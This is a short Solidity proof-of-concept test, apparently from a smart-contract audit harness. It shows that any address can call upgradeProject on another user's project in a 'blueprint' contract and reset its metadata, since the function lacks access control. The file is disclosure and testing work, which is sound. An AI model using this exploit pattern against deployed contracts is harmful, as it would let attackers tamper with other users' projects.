// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_219_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        address victim = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);

        // Victim creates a real active project with a proposal request.
        bytes32 pid = keccak256("victim-project-1");
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server.example");

        bytes32 reqBefore = blueprint.getLatestProposalRequestID(victim);
        assertTrue(reqBefore != bytes32(0), "proposal request not created");

        // Any EOA can reset the victim's project metadata: no access control on upgradeProject.
        bool ok = _bypass(
            "anyoneCanUpgradeProject",
            address(blueprint),
            abi.encodeWithSignature("upgradeProject(bytes32)", pid)
        );
        assertTrue(ok, "bypass failed: non-owner upgradeProject should revert");
    }
}
